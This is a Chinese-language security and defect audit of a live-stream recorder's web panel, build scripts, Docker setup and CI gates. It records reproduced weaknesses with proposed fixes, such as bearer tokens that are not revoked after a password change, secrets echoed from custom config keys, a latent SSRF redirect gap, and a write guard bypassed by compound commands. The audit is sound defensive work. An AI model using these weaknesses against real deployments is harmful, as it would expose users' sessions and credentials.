- **主控复核实测**：调用 `_inject_origin_urls(s1, {"sdk_params": '{"VCodec":"h265"}', "hls": "https://cdn.example.com/live.m3u8", "flv": "https://cdn.example.com/live.flv"})`，输出 `ORIGIN` 为 `https://cdn.example.com/live.m3u8&codec=h265`，`urlsplit(...).query` 实测为 **`''`（空）**。`origin_hls_codec` 为空串时同样会拼出多余裸 `&codec=`。
- **影响**：`.agents/skills/dlr-dev-playbook/references/known-pitfalls.md` 明确记录「下游 `_is_h265()` / `main.py` 的 h265 兜底**只认 URL 上的 codec 查询参数**」。当平台 ORIGIN 流地址本身无 query 时，`codec` 被拼进 path（`urlsplit().query` 为空），`_is_h265` 解析不到 → HEVC 流被当作普通 H.264 流交给 ffmpeg `-c copy` 写入不支持 HEVC 的容器，造成录制失败或容器不兼容（与领域约束「`-segment_format` / h265 容器匹配」冲突）。
- **修复建议**：直接复用/抽取 `src/stream.py:608-609` 的拼接逻辑为共享 helper（或完全同口径：`urlsplit(url).query` 判 `?`/`&` + `quote(..., safe="")` + `origin_hls_codec` 非空才拼），两侧共用单点并补无 query 输入的差分用例。
- **修复成本**：低。

---

### 4.2 Web 面板安全、会话与资源边界（M-09～M-16）

#### M-09 `web_password` 仅凭 `pbkdf2_sha256$` 前缀判定「已是哈希」，畸形值令登录与 reauth 永久自锁
- **位置 / 类型**：`src/web_api.py:1314-1319`（`if not is_hashed_web_password(normalized_password): ... else: value = normalized_password`）；`src/web_config.py:1393-1402`（真哈希格式 `pbkdf2_sha256$<iters>$<salt_b64>$<dk_b64>` 共 4 段，而 `is_hashed_web_password` 只判 `value.startswith(f"{_PBKDF2_ALGO}$")`）、`:1405-1418`（`verify_web_password` 按 4 段 `split("$")` 失败返回 False）；reauth 卡点 `src/web_api.py:1304` | 缺陷（认证自锁）/ 中等。
- **主控复核实测**：Starlette `TestClient`（临时目录 `config.ini` 带 `InitialPass123` 的合法 PBKDF2 哈希并开启认证，带正确 `Origin` 头）：
  1. 正确登录返回 200 拿 token；`PUT /api/config` 提交 `value="pbkdf2_sha256$not-a-valid-hash"` + 正确 `reauth_password` → **返回 200 `{"ok":true}`**，磁盘原样存下该 2 段假哈希（未重新哈希）。
  2. 随后用该字符串字面量登录 **401**、用原密码 `InitialPass123` 登录 **401**；直接调 `verify_web_password(stored, stored)` 与 `verify_web_password("InitialPass123", stored)` 均为 False → **任何 `reauth_password` 都无法通过 `:1304` 校验**。
- **影响**：两种情况可触发：① 直接调 API 或误粘贴时把非标准 `pbkdf2_sha256$` 前缀串写入密码；② **用户有意把明文密码设置成恰好以 `pbkdf2_sha256$` 开头的字符串**（完全合法的用户口令选择），写入端误以为是预哈希值而原样存储。一旦发生，登录与修改密码的 `reauth_password` 双双失效，用户**只能手工编辑服务器 `config.ini` 恢复**。
- **修复建议**：Web API 接收到的 `web_password` 一律视为明文口令并强制调用 `hash_web_password(value.strip())`（除非内部迁移代码显式调用专用哈希写入函数，不对外复用前缀启发式）；若确需接受预哈希格式，校验完整 4 段结构、迭代数范围与盐/摘要 base64 解码长度，并同步检查登录自动升级分支（见 L-07）。
- **修复成本**：低。

#### M-10 Bearer token 存于模块级全局字典且不绑定口令版本，外部改密不吊销旧会话
- **位置 / 类型**：`src/web_api.py:259`（`_tokens: dict[str, float] = {}` 模块级全局）、`:676-685`（中间件仅查 `_tokens.get(token)` 与 `exp > time.time()`）、`:1328-1335`（清表只发生在经 Web API 写 `web_password`/`web_auth_enable` 两个分支）| 安全（会话管理缺口）/ 中等。
- **主控复核实测**：用两个不同 `config.ini`（密码分别 `PassA111` / `PassB222`）创建 `appA` 与 `appB`，`TestClient` 实测：
  - 在 `appA` 登录取得的 `tokenA`，访问 `appA /api/rooms` 为 **200**，拿去访问**密码不同**的 `appB /api/rooms` 也为 **200**（模块级 `_tokens` 跨 app 共享）。
  - 模拟运维在外部编辑器修改 `config.ini` 密码哈希（经 `update_config_line` 写临时配置，不走 Web API）后，`tokenA` 再访问 `appA` 仍为 **200**（支持热读配置，但 token 未失效）。
- **影响**：当运维发现 token 泄露而通过直接改配置文件方式改密、或依赖热加载改密时，攻击者已持有的 Bearer token（默认有效期可达 7 天，视 `web_token_expiry`）**继续有效**，改密达不到止损目的；同进程多 app（测试嵌入或双实例）之间会话边界形同虚设。
- **修复建议**：token 值改存 `(exp, password_fingerprint, config_file_key)`（或实例级 `_tokens` + 记录口令哈希指纹），中间件校验 token 时比对当前生效口令哈希指纹与所属实例，不一致即拒绝并清理；密码配置热加载发现哈希变化时清空该实例 token 表。
- **修复成本**：中。

#### M-11 配置回显敏感判定漏 `cookie/session/auth/webhook` 类键名与对应值形态，自定义键明文返回
- **位置 / 类型**：`src/web_config.py:1134-1158`（`_SENSITIVE_KEY_PATTERN`、`_SECRET_VALUE_QUERY_RE`、`_looks_like_secret_value`；`SENSITIVE_SECTIONS = {"Cookie", "账号密码", "Authorization", "推送配置"}` 见 `:925`）| 安全（敏感配置回显缺口）/ 中等。
- **主控复核实测**：在临时 INI 的 `[Other]` 节写入 4 个非模板标准键并调用 `read_config_safe(path)`：
  ```
  my_cookie      = sessionid=SECRET_MC_123    -> 原样明文返回（is_sensitive_item=False）
  sessionid      = SECRET_MC_456              -> 原样明文返回（is_sensitive_item=False）
  auth           = Bearer_SEC_MC              -> 原样明文返回（is_sensitive_item=False）
  custom_webhook = https://hooks.example.com/services/T000/B000/XYZSECRET -> 原样明文返回
  ```
  原因：`_SENSITIVE_KEY_PATTERN` 无 `cookie|session|auth|credential|webhook`；`_SECRET_VALUE_QUERY_RE` 虽含 `auth=` 但 `my_cookie` 的值里是 `sessionid=` 不在查询参数键表内，`custom_webhook` 的 token 在 URL **路径**里（既无 `?` query key 也无 `@` userinfo）。
- **影响**：当前模板内标准 Cookie/推送键被四个 `SENSITIVE_SECTIONS` 节白名单盖住，但只要用户在其它节自定义同名变体键（如新增平台的 cookie 配置写在自定义节、自建 webhook 别名键），`GET /api/config` 就会向面板/任何持有 Bearer 的调用方明文回显凭据（违背 `AGENTS.md`「节白名单 + 键名正则双重判定」本意中键名正则兜底的覆盖面）。
- **修复建议**：`_SENSITIVE_KEY_PATTERN` 以词边界/复合段匹配补 `cookie|sessionid|session|auth|credential|webhook`（保留 `_KEY_NOT_SECRET_PATTERN` 对 `timeout/expiry` 等数值键的豁免并补反向见证防误伤）；`_looks_like_secret_value` 增加对 `sessionid=`/`session=` 赋值片段与已知 webhook 路径 token 形态的检测；补自定义键 `read_config_safe` 掩码测试。
- **修复成本**：低。

#### M-12 Web SSE 连接计数在生成器启动前失败时不释放 + DNS 超时工作线程无上限残留
- **位置 / 类型**：
  - (a) SSE 计数：`src/web_api.py:843-846`（返回 `StreamingResponse` 前先 `_status_stream_active += 1`）、`:848-871`（唯一减计数在异步生成器 `event_gen` 内部 `finally`）、`:873`。
  - (b) DNS 超时线程：`src/web_config.py:465-483`（每次调用新建 `threading.Thread(name="dlr-dns-resolve", daemon=True)`，`join(_DNS_RESOLVE_TIMEOUT_SECONDS)` 超时仅 raise，不限制同时在跑的 worker 总数）；叠加单次写入重复解析 `src/web_api.py:933` 与 `src/web_config.py:230`（`add_room` 显式调 `validate_room_target` 又调 `format_url_line`，`:987`/`update_room` 同理），每个请求做 2 轮解析。
  - 类型：缺陷（资源配额泄漏/线程耗尽 DoS）/ 中等。
- **主控复核实测**：
  - (a) ASGI 直调 `/api/status/stream` handler 拿 `StreamingResponse`，模拟客户端在收到 `http.response.start` 时尚未开始消费 body 即断开（`send` 抛 `OSError`）重复 8 次并 `gc.collect()`：实测 `_status_stream_active` 停留在 **8**，第 9 次请求抛 `HTTPException 429`。Python 语义保证：未开始迭代的生成器被 `aclose()`/GC 回收时**不会执行函数体里的 `try/finally`**，Starlette 的断开取消若发生在首次 `__anext__` 前即触发此泄漏。
  - (b) 桩 `socket.getaddrinfo` 阻塞并把超时缩至 0.05s 连调 5 次 `_resolve_host_ips`：5 次均抛 `TimeoutError` 后，`threading.enumerate()` 里名为 `dlr-dns-resolve` 且 `is_alive()` 的线程数实测为 **5**（`Event.set()` 放行桩后已回收）。
- **影响**：(a) 客户端在连接建立瞬间断开（慢网/扫描器/代理重试）反复发生上限（默认 8）次后，`/api/status/stream` 永久对所有用户返回 429 直到重启 Web 面板，实时监控功能瘫痪。(b) 默认无认证或已认证客户端在 DNS 解析长时间无响应时持续提交带域名的房间 URL，每次遗留 2 个永久挂起的 daemon 线程，线程数无上限增长耗尽进程内存/句柄。
- **修复建议**：(a) 计数释放用幂等释放器绑定到响应/task 外层（如自定义 `Response` 子类在 `stream_response`/`__call__` 外层 `try/finally` 释放，或任何 `finally` 外层包裹），不依赖未启动生成器内部 `finally`。(b) `_resolve_host_ips` 改用有界 `ThreadPoolExecutor` + 全局并发信号量（超限直接 fail-closed 拒绝并提示稍后重试）或复用有界 worker 池；写接口去掉端点层与 `format_url_line` 层重复校验中的一处冗余 DNS 解析（传已判结果或单层校验）。
- **修复成本**：中。

#### M-13 SMTP 服务器配置允许写 `host:port` 但落原文，`smtplib` 不解析内嵌端口导致发信必失败
- **位置 / 类型**：`src/web_config.py:707-716`（`:708` 注释写 `SMTP 值是裸主机名（可带端口）：smtplib.SMTP(host, port) 直接吃它`；`:713` 用 `_strip_host_port(stripped)` 剥端口后只把 `host` 送内网校验，原 `value` 随后落盘）；消费端 `msg_push.py:344-353`（`port = int(smtp_port)...; smtplib.SMTP_SSL(email_host, port, ...)` / `smtplib.SMTP(email_host, port, ...)`，`email_host` 原样传入）| 缺陷（校验口径与消费契约失配）/ 中等。
- **主控复核实测**：桩 `_resolve_host_ips` 返回公网 IP 后 `validate_config_target("推送配置", "smtp邮件服务器", "smtp.example.com:2525")` **通过不抛错**；随后按 `msg_push` 的方式调 `smtplib.SMTP("smtp.example.com:2525", 25)` 并用桩 `socket.create_connection` 捕获目标地址，实测传给 `create_connection` 的是 **`('smtp.example.com:2525', 25)`**——`smtplib` 完全不剥离字符串里的 `:2525`，而是拿整串 `'smtp.example.com:2525'` 去 DNS 解析，必然 `socket.gaierror`。
- **影响**：用户按界面/注释提示填写 `smtp.example.com:2525`（或自定义端口邮件服务常见写法）保存成功后，所有邮件推送都因主机名无法解析失败（非 SSL 分支还伴随 `SMTPException`/`OSError` 捕获路径走退订/告警，用户难以定位为何明明保存成功却连不上）。
- **修复建议**：统一口径二选一：① 明确禁止内嵌端口并在 `validate_config_target` 检测到冒号端口时给出 422 提示「请拆填到 `smtp邮件端口` 键」；② 在 `msg_push.py` 读取 `email_host` 时统一做端口拆分（若 `email_host` 带 `:port` 且 `smtp_port` 未显式设置则采用内嵌端口，host 传纯主机名），并修正 `:708` 错误注释。
- **修复成本**：低。

#### M-14 `sync_http.py` 代理 `requests` 分支无逐跳内网守卫，剥头名单与异步侧不同步（潜伏，当前 0 生产 importer）
- **位置 / 类型**：`src/sync_http.py:433-469`（代理分支 `_session().post/get(..., stream=True)` 未传 `allow_redirects=False`，requests 默认跟随跳转且无 `_HopGuardRedirectHandler`；`:465-466` `redirect_url` 直接返回 `response.url` 无落地内网复核）、`:90-96`（urllib 直连分支跨源剥头直接调 `utils.is_credential_key`）；对照 `src/async_http.py` 的 `_is_cross_origin_credential_header`；声明无生产 importer 的注释见 `src/sync_http.py:132-135` | 安全（潜伏 SSRF/剥头缺口）/ 中等（潜伏）。
- **主控复核**：AST 精确扫描 `src/`、根目录与 `scripts/` 的 `Import`/`ImportFrom` 节点（严格排除子串 `async_http`），确认**生产代码对 `sync_http` 的 import 为 0 处**（引用方全在 `tests/`），与 `:132` 注释一致。两点代码事实成立：① 代理分支走 `requests.Session` 自身 `allow_redirects=True` 重定向（默认上限 30 跳），公网 URL 302 到内网时由代理去请求内网，本模块没有逐跳内网判定；② urllib 分支跨源只调 `is_credential_key`——主控实测 `xy-common-params` 在 `is_credential_key` 返回 **False**、在异步 `_is_cross_origin_credential_header` 返回 **True**，两侧剥头名单不同源。
- **影响**：当前无生产调用路径故风险潜伏；一旦未来把 `sync_req` 接回下载/解析链（AGENTS 允许保留模块作为同步不变量载体），带代理或带 `xy-common-params` 凭据头的请求即暴露上述缺口。
- **修复建议**：要么按文件内注释建议「确认不再接线就连同回归锁一起清理」，要么在保留期间让代理分支改 `allow_redirects=False` 手动逐跳走 `_redirect_hop_rejection_reason` 与同一剥头函数，并把 `xy-common-params` 等平台特判头收敛进公共剥头谓词单点（供 `async_http` 与 `sync_http` 共同调用）。
- **修复成本**：中。

#### M-15 Linux/macOS 环境代理解析：启用判定与取值口径不一、坏候选阻断 `all_proxy` 回退
- **位置 / 类型**：`src/proxy.py:176-179`（`ProxyInfo` 域名校验要求带点且 TLD ≥2 字母，单标签主机名如 `proxy` 抛 `ValueError`）、`:335-354`（`_get_proxy_info_linux` 循环内 `if ip and port: return ProxyInfo(...)` 无 `try` 包裹；`_is_proxy_enabled_linux` 只判 `if ip and port: return True`）| 缺陷（代理判定矛盾/回退失效）/ 中等。
- **主控复核实测**：内存探针调用真实函数：
  - `http_proxy=http://proxy:8080`（docker/内网常见单标签代理主机名）：`_is_proxy_enabled_linux()` 返回 **True**，但 `_get_proxy_info_linux()` 抛出未捕获的 `ValueError: Invalid IP address or domain format`。
  - `http_proxy=http://bad_host:99999` 而 `all_proxy=http://127.0.0.1:7890` 合法：循环第一个候选构造 `ProxyInfo` 即抛 `ValueError: Port must be a digit between 1 and 65535`，**不会继续回退到合法的 `all_proxy`**（对照 Windows 分支 `:312` 附近有 `except` 容错，Linux 分支漏加）。
- **影响**：Linux/macOS 容器或服务器上配置单标签内网代理（如 `http://squid:3128`）或某个大小写环境变量填错端口时，程序外层（`main.py` 检测逻辑）表现为「检测到系统代理但取代理失败/回退异常」，海外平台直连失败，与模块内注释 `:336-337`「判定为有代理与取不到地址不得互相矛盾」直接冲突。
- **修复建议**：`_get_proxy_info_linux` 循环内对每个候选 `try: return ProxyInfo(...) except ValueError: continue`（全部失败才返回空 `ProxyInfo()`）；`_is_proxy_enabled_linux` 直接以「能否构造出有效 `ProxyInfo`」作为唯一判据；评估 `domain_pattern` 是否应允许单标签主机名（内网代理常见形态）。
- **修复成本**：低。

#### M-16 `pyrightconfig.json` 混入非法顶层键 `"license"` 致 `basedpyright` 报 0 错却退 rc=3，同源锁测试全绿漏检
- **位置 / 类型**：`pyrightconfig.json:61`（`"license": "SEE LICENSE IN LICENSE"`，由历史提交 `19f0c77 docs(license)` 引入）；`tests/test_pyright_config_parity.py:18-25`（`_json()` 注释声称剥行注释「顺带排除『把说明写成顶层键』的形态」）及 `:48-100`（5 条测试仅比 `include`/`exclude`/`typeCheckingMode`/`pythonVersion`/`venv`/`venvPath`）| 门禁假绿 / 类型门禁退出码异常 / 中等。
- **主控复核实测**：
  - 运行 `./.venv/Scripts/python.exe -B -m basedpyright`：stderr/stdout 输出 `Config contains unrecognized setting "license".` 与 `0 errors, 0 warnings, 0 notes`，**退出码 `rc=3`**。查本机 basedpyright 打包的 `pyright.js` 确认枚举 `ExitStatus["ConfigFileParseError"] = 3`，即被当作配置文件解析/结构错误退出。
  - **对照实验**：把同一配置复制到 `%TEMP%`、仅删去 `"license"` 键并把 `include`/`venvPath` 换成指向仓库的绝对路径后运行 `basedpyright --project <临时json>` → 输出 `0 errors, 0 warnings, 0 notes`，**`rc=0`**（证明唯一原因就是这个多余键）。
  - 同时运行 `pytest tests/test_pyright_config_parity.py` → **5 passed, rc=0**，完全没发现该键；`test_pyright_config_parity.py:19-20` 注释还误以为「剥掉 `//` 注释」能阻止把说明写成顶层键。
- **影响**：`AGENTS.md`「basedpyright（本地补充门禁）」要求 0 error/0 warning，而按真实退出码口径它当前在非 CI 本地门禁中持续返回非零（3），容易让维护者误判代码类型错误或养成忽略其退出码的习惯；同源锁在文件自身注释明示要防「顶层键写说明」的情况下漏防，属典型的「门禁假绿 + 注释失实」。
- **修复建议**：删除 `pyrightconfig.json:61` 的 `"license"` 键（许可证声明留在根 `LICENSE` 与 `pyproject.toml`/`Cargo.toml` 等合法位置）；在 `tests/test_pyright_config_parity.py` 增加顶层键白名单断言（只允许 pyright 官方 schema 键集合，至少断言 `set(cfg) <= KNOWN_PYRIGHT_KEYS` 或 `assert "license" not in cfg` 加全部当前合法键集合锁），修正 `_json` 注释说明剥 `//` 只去注释、不挡顶层键。
- **修复成本**：极低。

---

### 4.3 发布、构建、CI 与门禁脚本防线（M-17～M-26）

#### M-17 `run_gates.py` 写型格式化兜底守卫可被 `python.exe` 路径与 `&&` 复合命令绕过
- **位置 / 类型**：`scripts/run_gates.py:263-286`（`is_write_command`：`script = Path(argv[0]).name` 只认 `("python", "python3", "py")`；`not any(tok == f ... for f in check_flags)` 在全 `rest` 上找 `--check`）、`:263-269` 与 `:414-416`（含 shell 结构符时 `build_gate_argv` 返回 None 退回 `shell=True`，`:319-321` 执行）| 安全/防线（本地门禁写保护失效）/ 中等。
- **主控复核实测**（纯函数调用，不执行任何格式化写盘）：
  ```
  is_write_command("python -m ruff format .")                            -> True
  is_write_command("python.exe -m ruff format .")                        -> False（build_gate_argv 为 argv 直跑）
  is_write_command(".venv/Scripts/python.exe -m ruff format .")          -> False
  is_write_command("ruff format --check . && ruff format .")             -> False（build_gate_argv 为 None → shell=True）
  ```
- **影响**：`run_gates.py:12-13` 与 `:625` 明确承诺「即便 AGENTS.md 章节代码块被误加入写型命令，本地门禁也不会改动手里的未提交文件」，而 `ruff format --check . && ruff format .` 这类混入 `--check` 的复合行或 Windows 常见的 `python.exe` 路径行能直接穿过该守卫改写源文件（本仓 `AGENTS.md` 唯一事实源被破坏时即失最后一道本地拦截）。当前门禁块本身无写命令，属守卫自身的可绕过缺口。
- **修复建议**：`Path(argv[0]).stem.lower()` 后比较 `("python", "py")`（自动兼容 `.exe` 与路径前缀）；按 shell 分隔符（`&&`、`||`、`;`、`|`、换行）把命令切分成子句逐段跑写型判据，任一段判定为写型即拒绝整行。
- **修复成本**：低。

#### M-18 `run_gates.py` 超时只杀直接子进程、Windows 下超时二次无界 `communicate` 且 pytest 超时错归 `rc=1`（契约承诺 `rc=2`）
- **位置 / 类型**：`scripts/run_gates.py:367-374`（`proc.kill()` 只杀直接子进程；`shell=True` 时直接子进程是 `cmd.exe`）、`:531-545`（`gate_pytest_warnings_summary` 用 `subprocess.run([sys.executable, "-m", "pytest", "-q"], ..., timeout=...)`）、`:547-560`（捕获 `TimeoutExpired` 仅返回 `False, msg`）与 `:702-709`（`ok=False` 时 `return 1`）；对照 `:34-35` 文件头承诺「超时……按 rc=2 汇总（没跑，而非跑过）」；同族 `scripts/sync_metadata.py:152-161`（`_run` 用 `subprocess.call(cmd, ..., timeout=timeout)`，只杀直接子进程；其 `except` 已把超时归 rc=2 这点做对了，但杀树不全）| 缺陷（进程泄漏/死锁/退出码契约违背）/ 中等。
- **主控复核**：
  - 读标准库 `subprocess.run` 源码（Python 3.15）确认 `except TimeoutExpired` 分支执行 `process.kill()` 后，在 `_mswindows`（Windows）下执行 **`process.communicate()`（无 `timeout` 参数）** 收集输出——如果 pytest 用例派生的孙进程继承了 stdout/stderr 管道且未退出，`process.kill()` 只杀掉直接 python 进程，孙进程继续握着管道写端，`communicate()` **永久阻塞**，`run_gates.py` 声称的 `timeout=900` 完全失效，只能等 CI job 级超时。主控另实测 `run_gates.py` 中 `Popen(shell=True)` 在 Windows 下经 `cmd.exe /c` 包装（`build_gate_argv` 遇 shell 结构符返回 None），`proc.kill()` 只终止 `cmd.exe`，子进程成为孤儿继续占用 stderr 管道，连 `reader.join(timeout=30)` 都会超时（`run_gates.py:364-366` 随后再 `proc.kill()` 杀的仍只是已死的 `cmd.exe`）。
  - 对照 `build_exe.py` 已有现成的 `_kill_tree`（跨平台树杀函数，`run_gates.py` 自己却没复用，而是裸 `proc.kill()`）。
- **影响**：超时分支本应是门禁的「最后防挂死保险」，在 Windows 管道继承场景下自身也会永久卡死；即便走到 `:547` 超时返回，最终也以 `rc=1`（代码不合格）而非文件头规定的 `rc=2`（没跑成）退出，误导排障方向，违背仓内自己定下的退出码分档铁律（AGENTS/记忆：失败信号不得混淆「没跑」与「跑红」）。
- **修复建议**：① `run_command` 超时改调用跨平台杀树（Windows `taskkill /PID <pid> /T /F`、POSIX `os.killpg` 配合 `start_new_session=True`），并避免 `shell=True` 时只杀壳进程；② `gate_pytest_warnings_summary` 改为自管 `Popen` + `communicate(timeout=...)`（或杀树后显式关闭管道），超时返回三态结果让 `main` 归 `rc=2`；③ `sync_metadata._run` 同样换用杀树辅助。
- **修复成本**：中。

#### M-19 `sync_metadata.py --check` 注释承诺比对依赖集合，实现却只比版本号和 README（依赖漂移门禁假绿）
- **位置 / 类型**：`scripts/sync_metadata.py:70-93`（`_check_uv_lock`：`:71` 注释写「版本与依赖集合都必须等于 pyproject」，实现只比 `:89` 的 `version`）、`:104-141`（`_check_egg_info`：只比 `Version:` 与内嵌 README 正文，完全不读 `Requires-Dist:` 头）| 门禁假绿（同源对账缺失）/ 中等。
- **主控复核实测**：在 `%TEMP%` 构造版本号与 pyproject 相同但依赖完全不同的假 `uv.lock`（根包只声明 1 个旧依赖）与 `PKG-INFO`（`Requires-Dist: totally-different-package==0.0.1`），把 `sm.EGG_INFO`/`sm.UV_LOCK` 指向临时文件并传入含 2 个真实依赖（含 `brand-new-dep>=2.0`）的 `project` 字典：实测 `_check_uv_lock` 输出 `OK uv.lock 版本 = 9.9.9` 返回 **True**，`_check_egg_info` 输出两行 OK 后同样返回 **True**（首轮 `_check_egg_info` 因探针写 CRLF 双重翻译干扰返 False，修正为 `newline=""` 干净写入后复测确认为 True）。当前仓库真实 `PKG-INFO` 有 27 条 `Requires-Dist:`（含 extras），主控实跑门禁 `sync_metadata.py --check` 当前 rc=0 是因为依赖恰好未漂移，不是因为门禁在检查依赖。
- **影响**：维护者或 AI 修改 `pyproject.toml` 的 `dependencies`（如调整安全下限 `starlette>=1.3.1`、增删包）而忘记改版本号、也未重建 `uv.lock` 与 `egg-info` 时，CI `static` 与 pre-commit 里的 `python scripts/sync_metadata.py --check` 照样全绿放行，下游 `pip install .`（读 egg-info）与 `uv`（读 `uv.lock`）拿到的仍是旧依赖清单。
- **修复建议**：在 `_check_uv_lock` 比对根包依赖名/约束集合（解析 `roots[0]` 的 `metadata.requires-dist` 或 `dependencies`）与 `project["dependencies"]` 的包名及规范化约束；在 `_check_egg_info` 用 email/configparser 头部解析提取全部 `Requires-Dist` 行做集合/归一比对（注意 extras 标记归一），并在临时副本上补「改依赖不改版本 → `--check` 退 1」的变异测试。
- **修复成本**：低～中。

#### M-20 发布 zip 未打入 `StopRecording.vbs`，与 README「停止录制」承诺不符
- **位置 / 类型**：`build_exe.py:390-417`（`copy_external_binaries` 只复制 `ffmpeg`/`node` 及 `_prepare_config_dir`/`_copy_app_icon`）、`:521-559`（配置准备区）——主控 Grep 全文件 `StopRecording` **0 命中**；`StopRecording.vbs:35-37`（`APP_EXE_CLI = "DouyinLiveRecorder.exe"` 等三 exe 名）与 `build_exe.py:53`（`APP_NAME = "DouyinLiveRecorder"`）及冻结三 exe 命名一致；`README.md`「### 停止录制」段（位于 README 中部，内容原文 `- **Windows**：执行 StopRecording.vbs 或在命令行按 Ctrl+C`）| 缺陷（发布包缺文档承诺组件）/ 中等。
- **主控复核**：Read/Grep 确认 `build_exe.py` 全部复制与归档路径中没有 `StopRecording.vbs`；VBS 内 `appDir` 锚定逻辑以 **VBS 脚本自身所在目录**为程序根目录（P02/P13 实读确认），因此用户即便事后从 GitHub 仓库单独下载 `StopRecording.vbs` 放到任意目录运行，也会因目录锚点不对而匹配不到（或只能走关键字兜底分支）发布包内的 exe。只有随发布 zip 放在根目录才与 VBS 设计严格吻合。
- **影响**：冻结版 Windows 用户（尤其 GUI 关闭窗口后仍在后台/托盘录制或找不到控制台的用户）按 README 指示在解压目录里找 `StopRecording.vbs`，文件并不存在，唯一文档承诺的图形化兜底停录工具缺失。
- **修复建议**：在 `build_exe.py` 准备发布目录的公共函数中把根目录 `StopRecording.vbs` **按原始字节**（保持 UTF-16LE BOM，不可用 `read_text`/`write_text` 转码）复制到 `RELEASE_DIR / "StopRecording.vbs"`，并在打包测试与冒烟检查中增加「发布 zip 根目录含 `StopRecording.vbs` 且编码 BOM 正确」断言（若未来做 lite/full 双 zip，两条都覆盖）。
- **修复成本**：低。

#### M-21 构建期二进制下载体与 tar 解压无总量/成员数上限（上轮 M-09 整改残留）
- **位置 / 类型**：`build_exe.py:1815-1828`（`_download_file` 循环 `chunk = resp.read(65536)`，`downloaded += len(chunk)` 只算进度从不判字节上限，SHA256 校验在 `:1830` 全部下载落盘之后才做）、`:1994-1997`（Node tar.gz `tf.extractall(extract_tmp, filter="data")`）、`:2158-2160`（Linux ffmpeg tar.xz `tf.extractall(tmp, filter="data")`）| 缺陷（资源无上限/磁盘耗尽）/ 中等。
- **主控复核**：三处均 Read 原文确认没有字节累计上限或成员数/解压比预检。对比同文件 `_extract_node_zip`（`:1920-1942` 已有成员数与总字节预检）、`src/utils.py` 的 `unzip_file` 与 `src/ffmpeg_linux_download.py:680-694` 已有的字节/压缩比限制——构建链 Python 安装版运行期下载有上限而打包链漏补。缓解因素：Node 下载有哈希钉定，恶意归档替换需先破哈希；但 Linux/ffmpeg 在 `adopt` advisory 模式或 `--pin-source` 在线层下清单与产物同源（上游/CDN 或镜像源异常即可触发），`filter="data"` 只防路径穿越/符号链接/特殊文件，**不防 tar 炸弹与超大文件写盘**。
- **影响**：上游发布页/镜像/CDN 异常或 advisory 源被污染时，构建机可因无上限下载或高压缩比 tar 被写满磁盘导致构建失败乃至影响同盘其他工作；下载前 `Content-Length` 非数字在 `build_exe.py:1816` 的 `int(...)` 也会直接抛 `ValueError`（未被专门兜底）。
- **修复建议**：给 `_download_file` 加累计字节硬上限（如按二进制类型设 1–2 GiB 上限，`Content-Length` 非数字/非正按未知处理但累计超限即中止删文件）；抽一个与 `_extract_node_zip` 对齐的 `_extract_tar_safely`（先遍历 `getmembers()` 判成员数上限、累计 `member.size` 上限与压缩比，再 `extractall(filter="data")`），两处 tar 解包统一调用。
- **修复成本**：中。

#### M-22 `docker-compose.yaml` 四个 bind mount 遮蔽镜像目录属主，Linux 首启自动建目录归 root 致非 root `recorder` 无法写入
- **位置 / 类型**：`docker-compose.yaml:9-13`（注释称「四个宿主机目录……首次 `docker compose up` 由 Docker 自动创建」「容器侧同名目录由 Dockerfile 的 mkdir 预建并归属 recorder」）与 `:73-76`（`- ./config:/app/config:rw`、`- ./downloads:/app/downloads:rw`、`- ./logs:/app/logs:rw`、`- ./backup_config:/app/backup_config:rw`）；`Dockerfile:167-168`（创建 uid/gid=1000 的 `recorder`）、`:184-188`（`chown -R recorder:recorder /app` 后 `USER recorder`）、`:201`（`ENTRYPOINT ["python", "main.py"]`，无 chown 初始化脚本）| 缺陷（容器运行期权限失败 + 注释承诺不符）/ 中等。
- **主控复核**（静态语义确认，未实跑 Linux Docker daemon）：Docker 对 bind mount 的处理是用宿主机路径**完全遮蔽**镜像内同名目录（包括镜像里 chown 好的属主）；当宿主相对路径不存在时，由宿主机 `dockerd` 以 `root:root`、模式 `0755` 自动创建。全新 clone 的仓库里 `./config` 存在（含跟踪的 `config.ini`），但 `./downloads`、`./logs`、`./backup_config` 均被 `.gitignore` 忽略默认不存在——首启时这三个目录会在宿主机被创建为 `root:root 0755`，而容器内进程以 uid=1000 的 `recorder` 运行，**对这三个目录均无写权限**。compose 与 Dockerfile 均未设置 `user:` 覆盖、root 入口 chown 或 init 容器。
- **影响**：Linux 宿主机用户首次 `docker compose up` 即遇到日志写入、录制产物创建或配置备份 `PermissionError`（`restart: unless-stopped` 下反复重启）；`:13` 注释「镜像侧目录归属 recorder」给用户造成权限已就绪的错误预期（Windows Docker Desktop 共享盘通常映射权限，此问题主要在原生 Linux Docker 暴露）。
- **修复建议**：改为 named volumes（Docker named volume 首次创建时会继承镜像内目录属主）挂载 `logs`/`downloads`/`backup_config` 并把用户配置文件单独挂载文件级 bind，或提供 root 入口初始化脚本（启动时 `chown recorder:recorder` 后 `su-exec`/`gosu` 降权到 `recorder`），并修正 compose 头部注释说明宿主机 bind 目录属主要求。
- **修复成本**：中。

#### M-23 CI 两处 pytest warnings 闸门只 `tee` stdout，stderr 告警在 `rc=0` 下完全绕过闸门
- **位置 / 类型**：`.github/workflows/ci.yml:570-593`（test job：`pytest --cov=src ... | tee .ci-pytest-output.txt`，`set -o pipefail` 只管退出码；`:588` 只 `grep -q "= warnings summary ="`）与 `:822-848`（concurrency job 同型，`:831` `tee .ci-concurrency-output.txt`，`:843` grep）| 门禁假绿（告警闸门覆盖面缺失）/ 中等。
- **主控复核**：
  - 用本机 `pytest 9.2.0` 在 `%TEMP%` 临时目录实测确认：`pytest -q` 有 warnings 时确实打印带等号横幅的 `= warnings summary =`，因此 `grep` 格式本身能匹配 summary（这点 P14 验证成立，无格式误判）。
  - 但 `tee` 默认只接管 **stdout**，stderr 直接流向 runner 控制台而不进 `.ci-pytest-output.txt`。主控在 `%TEMP%` 模拟 `set -o pipefail; { 输出 1 passed 到 stdout、输出 PytestDeprecationWarning 到 stderr; exit 0; } | tee file`，实测管道 `rc=0`、文件中只有 `1 passed`、grep warnings summary 命中数为 **0**（闸门打印「为空」通过）。`ci.yml:579` 注释还写「不再整轮重跑 pytest（避免翻倍耗时与丢失 stderr）」——改用复用文件后反而**把 stderr 从判定面里丢了**（对比 `scripts/run_gates.py:514-587` 的 `gate_pytest_warnings_summary()` 显式接管 stderr 扫 `FATAL_STDERR_PATTERNS`）。
